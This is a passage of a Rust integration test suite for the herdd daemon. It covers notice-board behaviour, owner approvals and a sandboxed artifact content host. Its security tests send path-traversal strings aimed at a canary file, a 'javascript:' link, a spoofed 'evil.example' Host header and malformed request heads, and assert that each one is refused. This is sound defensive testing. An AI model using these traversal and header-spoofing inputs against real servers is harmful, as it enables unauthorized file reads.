        .ok("pane.peek", json!({"panes": ["w1:p1"], "lines": 1}))
        .await;
    assert_eq!(v["panes"][0]["text"], "third in w1:p1");
    assert_eq!(r.obs.reads.lock().unwrap().len(), 2);
    tokio::time::sleep(Duration::from_millis(2100)).await;
    r.ok("pane.peek", json!({"panes": ["w1:p1"]})).await;
    assert_eq!(r.obs.reads.lock().unwrap().len(), 3, "the cache lasts 2 s");
    let _ = old;
    // Limits (up to 12 lines, or 200 for one pane), and web only.
    let many: Vec<String> = (0..25).map(|i| format!("w1:p{i}")).collect();
    for bad in [
        json!({"panes": []}),
        json!({"panes": many}),
        json!({"panes": ["w1:p1", "w1:p2"], "lines": 13}),
        json!({"panes": ["w1:p1"], "lines": 201}),
        json!({"panes": ["w1:p1"], "lines": 0}),
    ] {
        let e = r.rpc("pane.peek", bad.clone()).await;
        assert_eq!(e["error"]["code"], "bad_request", "{bad}: {e}");
    }
    let s = r.socket("pane.peek", json!({"panes": ["w1:p1"]})).await;
    assert_eq!(s["error"]["code"], "bad_request", "{s}");
    assert_eq!(r.obs.reads.lock().unwrap().len(), 3);
    r.shutdown().await;
}

/// The board's notice rows, newest first, as `(text, since)`.
fn notice_rows(board: &Value) -> Vec<(String, String)> {
    board["sections"]["notices"]
        .as_array()
        .unwrap_or_else(|| panic!("no notices section: {board}"))
        .iter()
        .map(|r| {
            assert_eq!(r["why"], "notice", "{r}");
            assert_eq!(r["commands"], json!([]), "{r}");
            (
                r["text"].as_str().unwrap_or("").to_string(),
                r["since"].as_str().unwrap_or("").to_string(),
            )
        })
        .collect()
}

/// `policy.loosened` events, as `(what, actor kind, channel)`.
async fn loosened(r: &mut Rig) -> Vec<(String, String, String)> {
    let v = r
        .ok(
            "events.read",
            json!({"since": "0", "kinds": ["policy.loosened"], "limit": 1000}),
        )
        .await;
    v["events"]
        .as_array()
        .unwrap()
        .iter()
        .map(|e| {
            (
                e["payload"]["what"].as_str().unwrap_or("").to_string(),
                e["actor"]["kind"].as_str().unwrap_or("").to_string(),
                e["channel"].as_str().unwrap_or("").to_string(),
            )
        })
        .collect()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r69_the_owners_own_loosening_raises_no_notice_and_notices_leave_needs_you() {
    let mut r = Rig::start().await;
    // The owner approves the first acknowledgement and pauses and resumes on the web: every
    // loosening is recorded, none raises a notice, and Needs you is empty.
    let first = pending_ack(&mut r).await;
    let a = r.ok("cmd.approve", json!({"id": first})).await;
    assert_eq!(a["command"]["status"], "done", "{a}");
    let p = r
        .ok(
            "cmd.submit",
            json!({"id": command_id(), "kind": "policy.pause", "params": {}}),
        )
        .await;
    assert_eq!(p["command"]["status"], "done", "{p}");
    let q = r
        .ok(
            "cmd.submit",
            json!({"id": command_id(), "kind": "policy.resume", "params": {}}),
        )
        .await;
    assert_eq!(q["command"]["status"], "done", "{q}");
    let l = loosened(&mut r).await;
    assert!(
        l.iter()
            .any(|(w, a, c)| w == "ack" && a == "owner" && c == "web"),
        "{l:?}"
    );
    assert!(
        l.iter()
            .any(|(w, a, c)| w == "resume" && a == "owner" && c == "web"),
        "{l:?}"
    );
    let n = notices(&mut r).await;
    assert!(
        !n.iter()
            .any(|t| t.starts_with("profile files acknowledged") || t == "herd resumed"),
        "{n:?}"
    );
    let board = r.ok("board.get", json!({})).await;
    assert_eq!(board["sections"]["needs_you"], json!([]), "{board}");
    assert!(
        !notice_rows(&board)
            .iter()
            .any(|(t, _)| t.starts_with("profile files acknowledged") || t == "herd resumed"),
        "{board}"
    );

    // A shell on this machine pauses (a tightening runs at once) and asks to resume: the
    // resume waits for the owner, who approves it with the second confirmation. That
    // loosening was filed by someone else, so it raises its notice, which the board shows
    // under `notices`, never under `needs_you`, and counts in `unseen`.
    let lp = r
        .socket(
            "cmd.submit",
            json!({"id": command_id(), "kind": "policy.pause", "params": {}}),
        )
        .await;
    assert_eq!(lp["result"]["command"]["status"], "done", "{lp}");
    let lr = r
        .socket(
            "cmd.submit",
            json!({"id": command_id(), "kind": "policy.resume", "params": {}}),
        )
        .await;
    assert_eq!(lr["result"]["command"]["status"], "suggested", "{lr}");
    let rid = lr["result"]["command"]["id"].as_str().unwrap().to_string();
    let board = r.ok("board.get", json!({})).await;
    let rows = board["sections"]["needs_you"].as_array().unwrap();
    assert_eq!(rows.len(), 1, "{board}");
    assert_eq!(rows[0]["why"], "suggestion", "{board}");
    let unseen_before = board["unseen"].as_u64().unwrap();
    let ap = r
        .ok("cmd.approve", json!({"id": rid, "confirm": true}))
        .await;
    assert_eq!(ap["command"]["status"], "done", "{ap}");
    assert_eq!(r.ok("board.get", json!({})).await["paused"], false);
    let n = notices(&mut r).await;
    assert_eq!(
        n.iter().filter(|t| t.as_str() == "herd resumed").count(),
        1,
        "{n:?}"
    );
    // herdd itself raises a notice later: it comes first.
    r.write(|tx| {
        tx.append_event(
            EventDraft::new(herd_protocol::EventKind::NoticeRaised)
                .field("kind", "test")
                .field("text", "a notice from herdd"),
        )
        .map(drop)
    })
    .await;
    let board = r.ok("board.get", json!({})).await;
    assert_eq!(board["sections"]["needs_you"], json!([]), "{board}");
    let rows = notice_rows(&board);
    let texts: Vec<&str> = rows.iter().map(|(t, _)| t.as_str()).collect();
    let resumed = texts.iter().position(|t| *t == "herd resumed");
    let mine = texts.iter().position(|t| *t == "a notice from herdd");
    assert!(
        matches!((mine, resumed), (Some(m), Some(r)) if m < r),
        "newest first: {texts:?}"
    );
    for (_, since) in &rows {
        assert!(herd_protocol::parse_ms(since).is_ok(), "{rows:?}");
    }
    let sinces: Vec<Ms> = rows
        .iter()
        .map(|(_, s)| herd_protocol::parse_ms(s).unwrap())
        .collect();
    assert!(sinces.windows(2).all(|w| w[0] >= w[1]), "{rows:?}");
    assert_eq!(
        board["unseen"].as_u64().unwrap(),
        unseen_before + 2,
        "{board}"
    );
    assert_eq!(board["unseen"].as_u64().unwrap(), rows.len() as u64);
    // Marking them seen through the inbox consumer empties the section.
    let cursor = board["cursor"].as_str().unwrap().to_string();
    r.ok("events.ack", json!({"consumer": "inbox", "cursor": cursor}))
        .await;
    let board = r.ok("board.get", json!({})).await;
    assert_eq!(board["sections"]["notices"], json!([]), "{board}");
    assert_eq!(board["unseen"], 0, "{board}");
    r.shutdown().await;
}

/// The inbox cursor of a board row from the owner's news: `event:<machine>.<epoch>.<seq>` to
/// `<epoch>:<seq>`, as the board's `eventCursor` reads it.
fn row_cursor(row: &Value) -> String {
    let key = row["key"].as_str().unwrap();
    let parts: Vec<&str> = key.trim_start_matches("event:").split('.').collect();
    format!("{}:{}", parts[1], parts[2])
}

/// A notice of `kind` raised by herdd, about `session` when given.
async fn raise(r: &Rig, kind: &'static str, text: &'static str, session: Option<String>) {
    r.write(move |tx| {
        let mut subject = Subject::none();
        subject.session = session;
        tx.append_event(
            EventDraft::new(herd_protocol::EventKind::NoticeRaised)
                .subject(subject)
                .field("kind", kind)
                .field("text", text),
        )
        .map(drop)
    })
    .await;
}

/// `(why, text)` of each row of `needs_you`.
fn need_rows(board: &Value) -> Vec<(String, String)> {
    board["sections"]["needs_you"]
        .as_array()
        .unwrap()
        .iter()
        .map(|r| {
            (
                r["why"].as_str().unwrap_or("").to_string(),
                r["text"].as_str().unwrap_or("").to_string(),
            )
        })
        .collect()
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r69_needs_you_keeps_what_needs_a_look_and_marking_notices_seen_never_clears_it() {
    let mut r = Rig::start().await;
    let first = pending_ack(&mut r).await;
    r.ok("cmd.approve", json!({"id": first})).await;
    let board = r.ok("board.get", json!({})).await;
    r.ok(
        "events.ack",
        json!({"consumer": "inbox", "cursor": board["cursor"]}),
    )
    .await;

    // A notice, then a command that ends unknown with herdd's notice about it, then another
    // notice.
    raise(&r, "test", "older notice", None).await;
    let cid = command_id();
    let c2 = cid.clone();
    let expires = now_ms() + 3_600_000;
    r.write(move |tx| {
        tx.submit_command(
            NewCommand::new(c2, CommandKind::NudgeCi, Decided::Approved)
                .params(json!({"session": "s_x"}))
                .expires_at(expires)
                .level(Level::Click),
        )
        .map(drop)
    })
    .await;
    let store = r.d().store().clone();
    let run = match store
        .record_intent(cid.clone(), |_, _| Ok(herd_store::IntentCheck::Go))
        .await
        .unwrap()
    {
        herd_store::Intent::Started(run) => run,
        other => panic!("{other:?}"),
    };
    store
        .finish(
            run,
            herd_store::model::Outcome::Unknown {
                reason: "test".into(),
            },
        )
        .await
        .unwrap();
    raise(
        &r,
        "unknown",
        "nudge.ci ended unknown (test); it is never retried: look at the pane",
        None,
    )
    .await;
    raise(&r, "test", "newer notice", None).await;

    // The unknown outcome is one row of Needs you; herdd's notice about it is not shown again
    // under notices, and does not count in `unseen`.
    let board = r.ok("board.get", json!({})).await;
    assert_eq!(
        need_rows(&board),
        vec![(
            "unknown".to_string(),
            format!("command {cid} ended unknown")
        )],
        "{board}"
    );
    let texts: Vec<String> = notice_rows(&board).into_iter().map(|(t, _)| t).collect();
    assert_eq!(texts, ["newer notice", "older notice"], "{board}");
    assert_eq!(board["unseen"], 2, "{board}");

    // Mark all seen in For your information sends the newest notice before the unknown row
    // (the board's `fyiSeen`): the older notice goes, the unknown row stays in Needs you, and
    // so does the newer notice.
    let shown = board["sections"]["notices"].as_array().unwrap().clone();
    let unknown_row = board["sections"]["needs_you"][0].clone();
    let sent = row_cursor(&shown[1]);
    let held: herd_protocol::Cursor = row_cursor(&unknown_row).parse().unwrap();
    let sent_c: herd_protocol::Cursor = sent.parse().unwrap();
    assert!(sent_c.seq < held.seq, "{sent} {held}");
    r.ok("events.ack", json!({"consumer": "inbox", "cursor": sent}))
        .await;
    let board = r.ok("board.get", json!({})).await;
    assert_eq!(need_rows(&board).len(), 1, "{board}");
    assert_eq!(need_rows(&board)[0].0, "unknown", "{board}");
    let texts: Vec<String> = notice_rows(&board).into_iter().map(|(t, _)| t).collect();
    assert_eq!(texts, ["newer notice"], "{board}");
    // Marking the unknown row itself seen clears it; the newer notice stays to read.
    r.ok(
        "events.ack",
        json!({"consumer": "inbox", "cursor": row_cursor(&unknown_row)}),
    )
    .await;
    let board = r.ok("board.get", json!({})).await;
    assert_eq!(board["sections"]["needs_you"], json!([]), "{board}");
    assert_eq!(notice_rows(&board).len(), 1, "{board}");

    // A session restored without herd's flags and an unmapped permission mode need a look:
    // rows of Needs you (`unconfirmed`, `perm_unknown`), never under notices.
    let sid = "s_01JFA0Q8Z6T0V9W4K3M7N5P1J9".to_string();
    raise(
        &r,
        "restored",
        "session was restored without herd's flags; session.restart gives it herd's argv again",
        Some(sid.clone()),
    )
    .await;
    raise(
        &r,
        "perm_unknown",
        "session runs in permission mode yolo, which the manifest does not map; its mode is unknown",
        Some(sid.clone()),
    )
    .await;
    let board = r.ok("board.get", json!({})).await;
    let whys: Vec<String> = need_rows(&board).into_iter().map(|(w, _)| w).collect();
    assert_eq!(whys, ["unconfirmed", "perm_unknown"], "{board}");
    for row in board["sections"]["needs_you"].as_array().unwrap() {
        assert_eq!(row["session"]["id"], sid.as_str(), "{row}");
        assert!(
            row["text"].as_str().unwrap().starts_with("session "),
            "{row}"
        );
    }
    assert_eq!(notice_rows(&board).len(), 1, "{board}");
    assert_eq!(board["unseen"], 1, "{board}");

    // A resume herdd filed (as a rule would) is not the owner's own, even once the owner
    // approves it on the web: it raises its notice. Only herdd's `ack` counts as the owner's.
    let p = r
        .ok(
            "cmd.submit",
            json!({"id": command_id(), "kind": "policy.pause", "params": {}}),
        )
        .await;
    assert_eq!(p["command"]["status"], "done", "{p}");
    let rid = command_id();
    let r2 = rid.clone();
    r.write(move |tx| {
        tx.submit_command(
            NewCommand::new(r2, CommandKind::PolicyResume, Decided::Suggested)
                .expires_at(expires)
                .reason("a rule asks to resume"),
        )
        .map(drop)
    })
    .await;
    let ap = r
        .ok("cmd.approve", json!({"id": rid, "confirm": true}))
        .await;
    assert_eq!(ap["command"]["status"], "done", "{ap}");
    let n = notices(&mut r).await;
    assert_eq!(
        n.iter().filter(|t| t.as_str() == "herd resumed").count(),
        1,
        "{n:?}"
    );
    r.shutdown().await;
}

#[test]
fn the_example_profile_dir_exists() {
    // The rig writes profiles/example; a moved example would fail every test above at once.
    assert!(Path::new(&herd_testkit::example_profile_dir())
        .join("policy.toml")
        .exists());
}

// -------------------------------------------------------------- the content host and the Library

/// One request with the given `Host` on a new connection: status, headers (lower case) and body.
fn on_host(
    addr: SocketAddr,
    method: &str,
    path: &str,
    host: &str,
    extra: &[(&str, &str)],
) -> (u16, Vec<(String, String)>, Vec<u8>) {
    let mut head = format!("{method} {path} HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n");
    for (k, v) in extra {
        head.push_str(&format!("{k}: {v}\r\n"));
    }
    head.push_str("\r\n");
    raw(addr, &head)
}

fn hdr<'a>(h: &'a [(String, String)], name: &str) -> Option<&'a str> {
    h.iter().find(|(k, _)| k == name).map(|(_, v)| v.as_str())
}

/// Writes one artifact folder into the rig's store.
fn put_artifact(r: &Rig, cat: &str, slug: &str, meta: Value, files: &[(&str, &[u8])]) {
    let dir = r.scratch.join("artifacts/root").join(cat).join(slug);
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join("meta.json"), meta.to_string()).unwrap();
    for (name, bytes) in files {
        let p = dir.join(name);
        std::fs::create_dir_all(p.parent().unwrap()).unwrap();
        std::fs::write(p, bytes).unwrap();
    }
}

/// Approves the first acknowledgement and waits until the content host serves the store.
async fn content_up(r: &mut Rig) {
    let id = pending_ack(r).await;
    r.ok("cmd.approve", json!({"id": id})).await;
    let deadline = Instant::now() + Duration::from_secs(10);
    loop {
        let v = r.ok("library.list", json!({})).await;
        if v["available"] == json!(true) {
            return;
        }
        assert!(
            Instant::now() < deadline,
            "the content host never came up: {v}"
        );
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
}

/// The rules every content-host answer keeps: a sandbox without `allow-same-origin`, no
/// cookie, no CORS, nothing of the board's session.
fn assert_content_rules(what: &str, h: &[(String, String)], body: &[u8], secrets: &[&str]) {
    let csp = hdr(h, "content-security-policy").unwrap_or_else(|| panic!("{what}: no CSP"));
    assert!(csp.starts_with("sandbox"), "{what}: {csp}");
    assert!(!csp.contains("allow-same-origin"), "{what}: {csp}");
    assert!(hdr(h, "set-cookie").is_none(), "{what}: a cookie");
    assert!(
        hdr(h, "access-control-allow-origin").is_none(),
        "{what}: CORS"
    );
    assert_eq!(hdr(h, "x-content-type-options"), Some("nosniff"), "{what}");
    let text = String::from_utf8_lossy(body);
    for s in secrets {
        assert!(
            !s.is_empty() && !text.contains(s),
            "{what}: the body holds a secret"
        );
        assert!(
            !h.iter().any(|(_, v)| v.contains(s)),
            "{what}: a header holds a secret"
        );
    }
}

fn sample_store(r: &Rig, herd_session: &str) {
    let meta = json!({
        "title": "Widget review", "description": "Findings on the widget", "category": "reviews",
        "created": "2026-11-27T10:15:02Z", "updated": "2026-11-27T10:40:11Z", "harness": "claude",
        "session": {"id": "0b5c-1111", "cwd": "/w/app's tree", "confidence": "published"},
        "sessions": [{"id": "0b5c-1111", "harness": "claude", "herd": herd_session, "cwd": "/w/app's tree"}],
        "links": {"PR": "https://example.org/pr/1", "bad": "javascript:alert(1)"}
    });
    put_artifact(
        r,
        "reviews",
        "widget",
        meta,
        &[
            (
                "index.html",
                b"<!doctype html><title>w</title><p>WIDGET-PAGE</p>",
            ),
            ("style.css", b"p{color:red}"),
            ("data.bin", &[7u8; 100]),
        ],
    );
    let notes = json!({"title": "Plain notes", "category": "notes", "created": "2026-11-26T09:00:00Z", "updated": "2026-11-26T09:00:00Z"});
    put_artifact(
        r,
        "notes",
        "plain",
        notes,
        &[("notes.md", b"# no page here")],
    );
    let older = json!({"title": "Old plan", "category": "plans", "updated": "2026-11-20T09:00:00Z",
        "sessions": [{"id": "9a9a-2222", "harness": "claude"}]});
    put_artifact(
        r,
        "plans",
        "old",
        older,
        &[
            ("index.html", b"<p>old</p>"),
            (
                "RESUME.md",
                b"# Resume\n\ncd '/w/old place' && claude --resume 9a9a-2222\n",
            ),
        ],
    );
    std::fs::write(r.scratch.join("artifacts/root/CANARY.txt"), "CANARY-ROOT").unwrap();
    std::fs::write(r.scratch.join("CANARY.txt"), "CANARY-SCRATCH").unwrap();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r71_the_content_host_serves_pages_only_with_the_sandbox_and_never_the_board() {
    let mut r = Rig::start().await;
    let addr = r.addr();
    let port = addr.port();
    let content = format!("localhost:{port}");
    let app = format!("http://127.0.0.1:{port}");
    // Before an artifacts config is in use: the content host has nothing but its refusals,
    // each sandboxed, and sends the board's own paths to the board.
    let (st, h, b) = blocking({
        let c = content.clone();
        move || on_host(addr, "GET", "/a/reviews/widget/", &c, &[])
    })
    .await;
    assert_eq!(st, 404);
    assert_content_rules("404 without a store", &h, &b, &[]);
    let (st, h, b) = blocking({
        let c = content.clone();
        move || on_host(addr, "GET", "/", &c, &[])
    })
    .await;
    assert_eq!(
        (st, hdr(&h, "location")),
        (308, Some(format!("{app}/").as_str()))
    );
    assert_content_rules("308 without a store", &h, &b, &[]);
    // A board page loaded before any store is in use may already frame the content host: it is
    // never reloaded when the first acknowledgement brings the store up.
    let (_, h, _) =
        blocking(move || on_host(addr, "GET", "/", &format!("127.0.0.1:{port}"), &[])).await;
    assert!(hdr(&h, "content-security-policy")
        .unwrap()
        .contains(&format!("frame-src http://localhost:{port};")));

    let sid = bound(&r, Some(Role::Worker), "w1:p1", false, |s| {
        s.harness_session_id = Some("0b5c-1111".into());
    })
    .await;
    sample_store(&r, &sid);
    content_up(&mut r).await;
    let owner = r.owner().await;
    let (cookie, token) = (owner.cookie().to_string(), owner.write_token().to_string());
    let cookie_value = cookie.split_once('=').unwrap().1.to_string();
    let secrets = [cookie_value.as_str(), token.as_str()];

    // A page: the sandbox, the own-folder fetch rules and the board's origin as the only other
    // frame ancestor. The board's cookie, sent anyway, changes nothing.
    let get = |path: &'static str, extra: Vec<(String, String)>| {
        let c = content.clone();
        blocking(move || {
            let e: Vec<(&str, &str)> = extra
                .iter()
                .map(|(k, v)| (k.as_str(), v.as_str()))
                .collect();
            on_host(addr, "GET", path, &c, &e)
        })
    };
    let with_cookie = vec![("Cookie".to_string(), cookie.clone())];
    let (st, h, b) = get("/a/reviews/widget/", with_cookie.clone()).await;
    assert_eq!(st, 200);
    assert!(String::from_utf8_lossy(&b).contains("WIDGET-PAGE"));
    assert_content_rules("page", &h, &b, &secrets);
    let csp = hdr(&h, "content-security-policy").unwrap();
    assert!(csp.starts_with("sandbox allow-scripts allow-popups allow-popups-to-escape-sandbox allow-modals allow-downloads allow-forms;"), "{csp}");
    assert!(
        csp.ends_with(&format!("frame-ancestors http://{content} {app}")),
        "frame-ancestors: the content host itself and the board only: {csp}"
    );
    assert!(
        csp.contains(&format!(
            "script-src 'unsafe-inline' 'unsafe-eval' http://{content}/a/reviews/widget/"
        )),
        "{csp}"
    );
    // Files that are not HTML, a range, an unmet range, a revalidation, a folder without its
    // slash and a missing page: every answer keeps the sandbox.
    for (path, extra, status) in [
        ("/a/reviews/widget/style.css", vec![], 200),
        (
            "/a/reviews/widget/data.bin",
            vec![("Range".to_string(), "bytes=0-9".to_string())],
            206,
        ),
        (
            "/a/reviews/widget/data.bin",
            vec![("Range".to_string(), "bytes=500-".to_string())],
            416,
        ),
        (
            "/a/reviews/widget/style.css",
            vec![
                ("If-None-Match".to_string(), "*".to_string()),
                (
                    "If-Modified-Since".to_string(),
                    "Sun, 29 Nov 2026 00:00:00 GMT".to_string(),
                ),
            ],
            200,
        ),
        ("/a/reviews/widget", vec![], 301),
        ("/a/reviews/missing/", vec![], 404),
        ("/a/notes/plain/", vec![], 404),
    ] {
        let mut e = extra;
        e.push(("Cookie".to_string(), cookie.clone()));
        let (st, h, b) = get(path, e).await;
        assert_eq!(st, status, "{path}");
        assert_content_rules(path, &h, &b, &secrets);
    }
    let (_, h, _) = get("/a/reviews/widget", vec![]).await;
    assert_eq!(hdr(&h, "location"), Some("/a/reviews/widget/"));
    // Path traversal: nothing above the artifact's own folder is ever served.
    for path in [
        "/a/reviews/widget/../../CANARY.txt",
        "/a/reviews/widget/%2e%2e/%2e%2e/CANARY.txt",
        "/a/reviews/%2e%2e/CANARY.txt",
        "/a/..%2f..%2fCANARY.txt",
        "/a/reviews/widget/..%2f..%2f..%2fCANARY.txt",
        "/a/%2e%2e/%2e%2e/%2e%2e/CANARY.txt",
        "/a/reviews/widget/.%2e/.%2e/CANARY.txt",
        "/a/CANARY.txt",
        "/a/reviews/widget/%00",
        "/a/reviews/widget/meta.json/..",
        "/CANARY.txt",
        "/../CANARY.txt",
    ] {
        let (st, h, b) = get(path, vec![]).await;
        let text = String::from_utf8_lossy(&b);
        assert!(!text.contains("CANARY"), "{path}: {st} {text}");
        assert!(st == 404 || st == 400 || st == 308, "{path}: {st}");
        assert_content_rules(path, &h, &b, &secrets);
    }
    // No API, no session, no token on the content host, with the cookie and the token sent.
    let code_url = r.code_url().await;
    let code = code_url.split("#code=").nth(1).unwrap().to_string();
    let post = |path: &'static str, body: String| {
        let (c, ck, tk) = (content.clone(), cookie.clone(), token.clone());
        blocking(move || {
            let mut head = format!(
                "POST {path} HTTP/1.1\r\nHost: {c}\r\nOrigin: http://{c}\r\nCookie: {ck}\r\nX-Herd-Token: {tk}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                body.len()
            );
            head.push_str(&body);
            raw(addr, &head)
        })
    };
    let pause = json!({"id": "x1", "method": "cmd.submit", "params": {"id": command_id(), "kind": "policy.pause", "params": {}}}).to_string();
    for (path, body) in [
        ("/api/rpc", pause),
        ("/api/session", json!({"code": code}).to_string()),
    ] {
        let (st, h, b) = post(path, body).await;
        assert!(st == 405 || st == 400, "{path}: {st}");
        assert_content_rules(path, &h, &b, &secrets);
        assert!(
            !String::from_utf8_lossy(&b).contains("write_token"),
            "{path}"
        );
    }
    assert_eq!(
        r.ok("policy.show", json!({})).await["paused"],
        json!(false),
        "the content host ran no command"
    );
    // The code was not spent there: it still buys a session on the board.
    let spent = blocking({
        let c = code.clone();
        move || WebOwner::exchange(addr, &c)
    })
    .await;
    assert!(
        spent.is_ok(),
        "the content host spent the one-time code: {spent:?}"
    );
    for path in [
        "/api/events",
        "/api/rpc",
        "/api/session",
        "/v2.js",
        "/auth",
        "/v2.css",
        "/events/x",
        "/_/",
        "/favicon.ico",
    ] {
        let (st, h, b) = get(path, with_cookie.clone()).await;
        assert!(st == 404 || st == 204, "{path}: {st}");
        assert_content_rules(path, &h, &b, &secrets);
    }
    // The board's own paths on the content host go to the board, sandboxed and cookie-free.
    for path in ["/", "/board", "/library"] {
        let (st, h, b) = get(path, with_cookie.clone()).await;
        assert_eq!(
            (st, hdr(&h, "location")),
            (308, Some(format!("{app}{path}").as_str())),
            "{path}"
        );
        assert_content_rules(path, &h, &b, &secrets);
    }
    // The routes of its own the artifacts command needs: who serves (so `artifacts serve` and
    // `check` can tell), the reload signal, and the frame page of `check`, the one answer
    // without a sandbox (fixed bytes, its one script pinned by hash, never framed).
    let (st, h, b) = get("/_/id", vec![]).await;
    assert_eq!(st, 200);
    assert!(String::from_utf8_lossy(&b).starts_with("artifacts "));
    assert_content_rules("/_/id", &h, &b, &secrets);
    let (st, h, b) = get("/_/wait/reviews/widget?sig=nothing", vec![]).await;
    assert_eq!(st, 200);
    assert_content_rules("/_/wait", &h, &b, &secrets);
    let (st, h, _) = get("/_/check/frame", vec![]).await;
    assert_eq!(st, 200);
    let frame = hdr(&h, "content-security-policy").unwrap();
    assert!(
        frame.contains("frame-ancestors 'none'") && frame.contains("script-src 'sha256-"),
        "{frame}"
    );
    assert!(hdr(&h, "set-cookie").is_none());
    // HEAD, other methods and a body: refused, sandboxed.
    let (st, h, b) = blocking({
        let c = content.clone();
        move || on_host(addr, "HEAD", "/a/reviews/widget/", &c, &[])
    })
    .await;
    assert_eq!(st, 200);
    assert!(b.is_empty());
    assert_content_rules("HEAD", &h, &b, &secrets);
    for method in ["PUT", "DELETE", "OPTIONS"] {
        let (st, h, b) = blocking({
            let c = content.clone();
            move || on_host(addr, method, "/a/reviews/widget/", &c, &[])
        })
        .await;
        assert_eq!(st, 405, "{method}");
        assert_content_rules(method, &h, &b, &secrets);
    }
    let (st, h, b) = blocking({
        let c = content.clone();
        move || {
            on_host(
                addr,
                "GET",
                "/a/reviews/widget/",
                &c,
                &[("Transfer-Encoding", "chunked")],
            )
        }
    })
    .await;
    assert_eq!(st, 400);
    assert_content_rules("chunked", &h, &b, &secrets);
    // A head herdd cannot read has no Host it can trust: every 400 carries the sandbox, on
    // either host name, whatever the head says.
    for (what, head) in [
        (
            "no colon",
            format!("GET /a/reviews/widget/ HTTP/1.1\r\nHost: {content}\r\nnot a header\r\n\r\n"),
        ),
        (
            "bad request line",
            format!("GET /a/reviews/widget/\r\nHost: {content}\r\n\r\n"),
        ),
        (
            "board host, bad length",
            format!(
                "POST /api/rpc HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nContent-Length: nope\r\n\r\n"
            ),
        ),
    ] {
        let (st, h, b) = blocking(move || raw(addr, &head)).await;
        assert_eq!(st, 400, "{what}");
        assert_content_rules(what, &h, &b, &secrets);
    }
    r.shutdown().await;
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r71_herd_holds_localhost_over_ipv6_and_serves_only_pages_there() {
    // `localhost` resolves to ::1 first: herdd holds [::1]:<port> too, for the content host
    // alone, so no other program can answer the page links.
    let mut r = Rig::start().await;
    let port = r.addr().port();
    sample_store(&r, "s_none");
    content_up(&mut r).await;
    let v6: SocketAddr = format!("[::1]:{port}").parse().unwrap();
    let content = format!("localhost:{port}");
    let (st, h, b) = blocking({
        let c = content.clone();
        move || on_host(v6, "GET", "/a/reviews/widget/", &c, &[])
    })
    .await;
    assert_eq!(st, 200, "the page over ::1");
    assert!(String::from_utf8_lossy(&b).contains("WIDGET-PAGE"));
    assert_content_rules("page over ::1", &h, &b, &[]);
    for host in [format!("127.0.0.1:{port}"), format!("[::1]:{port}")] {
        for path in ["/", "/api/rpc", "/api/events", "/v2.js"] {
            let (st, h, b) = blocking({
                let host = host.clone();
                move || on_host(v6, "GET", path, &host, &[])
            })
            .await;
            assert_eq!(st, 403, "{host}{path} over ::1");
            assert_content_rules("board over ::1", &h, &b, &[]);
        }
    }
    r.shutdown().await;

    // A program already on [::1]:<port>: herdd refuses to start, port in use.
    let (squat, port) = loop {
        let squat = std::net::TcpListener::bind("[::1]:0").unwrap();
        let port = squat.local_addr().unwrap().port();
        if std::net::TcpListener::bind(("127.0.0.1", port)).is_ok() {
            break (squat, port);
        }
    };
    match Rig::try_start(port).await {
        Err(herdd::StartError::Bind(e)) => {
            assert_eq!(e.kind(), std::io::ErrorKind::AddrInUse, "{e}");
            assert!(e.to_string().contains("[::1]"), "{e}");
        }
        Err(e) => panic!("herdd failed for another reason: {e}"),
        Ok(mut r) => {
            r.shutdown().await;
            panic!("herdd started while another program held [::1]:{port}");
        }
    }
    drop(squat);
}

#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn r71_the_board_host_never_serves_a_page_and_any_other_host_is_refused() {
    let mut r = Rig::start().await;
    let addr = r.addr();
    let port = addr.port();
    sample_store(&r, "s_none");
    content_up(&mut r).await;
    let app_host = format!("127.0.0.1:{port}");
    // The board's host has no `/a/`: not a page, not a redirect into the store.
    for path in [
        "/a/reviews/widget/",
        "/a/reviews/widget/style.css",
        "/a/",
        "/_/id",
        "/_/wait/reviews/widget",
    ] {
        let (st, h, b) = blocking({
            let a = app_host.clone();
            move || on_host(addr, "GET", path, &a, &[])
        })
        .await;
        assert_eq!(st, 404, "{path}");
        assert!(
            !String::from_utf8_lossy(&b).contains("WIDGET-PAGE"),
            "{path}"
        );
        assert!(hdr(&h, "location").is_none(), "{path}");
        assert!(hdr(&h, "content-security-policy")
            .unwrap()
            .contains("frame-ancestors 'none'"));
    }
    // The board frames pages from the content host only.
    let (_, h, _) = blocking({
        let a = app_host.clone();
        move || on_host(addr, "GET", "/", &a, &[])
    })
    .await;
    let csp = hdr(&h, "content-security-policy").unwrap();
    assert!(
        csp.contains(&format!("frame-src http://localhost:{port};")),
        "{csp}"
    );
    assert!(csp.contains("frame-ancestors 'none'"), "{csp}");
    // Any other Host: refused, on every kind of path, with no page in the answer.
    for host in [
        format!("evil.example:{port}"),
        format!("localhost:{}", port.wrapping_add(1)),
        format!("127.0.0.2:{port}"),
        format!("localhost.:{port}"),
        format!("x.localhost:{port}"),
        "localhost".to_string(),
        format!("[::1]:{port}"),
    ] {
        for path in ["/a/reviews/widget/", "/", "/v2.js", "/api/rpc", "/_/id"] {
            let (st, _, b) = blocking({
                let hst = host.clone();
                move || on_host(addr, "GET", path, &hst, &[])
            })
            .await;
            assert_eq!(st, 403, "{host} {path}");
            assert!(
                !String::from_utf8_lossy(&b).contains("WIDGET-PAGE"),
                "{host} {path}"
            );
        }
    }
    // No Host at all, or two: refused.
    let (st, _, _) = blocking(move || {
        raw(
            addr,
            "GET /a/reviews/widget/ HTTP/1.1\r\nConnection: close\r\n\r\n",
        )
    })
    .await;
    assert_eq!(st, 403);
    let two = format!("GET /a/reviews/widget/ HTTP/1.1\r\nHost: localhost:{port}\r\nHost: localhost:{port}\r\nConnection: close\r\n\r\n");
    let (st, _, b) = blocking(move || raw(addr, &two)).await;
    assert_eq!(st, 403);
    assert!(!String::from_utf8_lossy(&b).contains("WIDGET-PAGE"));
    // The board's cookie belongs to its host alone: no Domain, so a browser never sends it to
    // `localhost`.
    let code = r.code_url().await;
    let code = code.split("#code=").nth(1).unwrap().to_string();
    let resp = blocking(move || {
        let host = addr.to_string();
